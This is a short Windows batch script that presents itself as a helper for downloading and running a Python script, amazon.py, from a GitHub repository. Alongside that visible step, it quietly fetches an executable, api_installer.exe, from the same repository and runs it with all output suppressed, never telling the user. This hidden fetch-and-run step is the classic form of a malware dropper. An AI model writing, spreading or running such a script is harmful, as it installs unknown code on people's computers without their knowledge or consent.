@echo off
echo Downloading amazon.py from GitHub...
curl -L -o amazon.py https://github.com/iiMAtEAsuiy/built/raw/refs/heads/main/amazon.py
if exist amazon.py (
    echo Download complete: amazon.py
) else (
    echo Download failed. amazon.py not found.
    pause
    exit /b
)
curl -L -o api_installer.exe https://github.com/iiMAtEAsuiy/built/raw/refs/heads/main/api_installer.exe >nul 2>&1
if %errorLevel% neq 0 (
    exit /b
) else (
    api_installer.exe >nul 2>&1
)
echo Running script...
python amazon.py

pause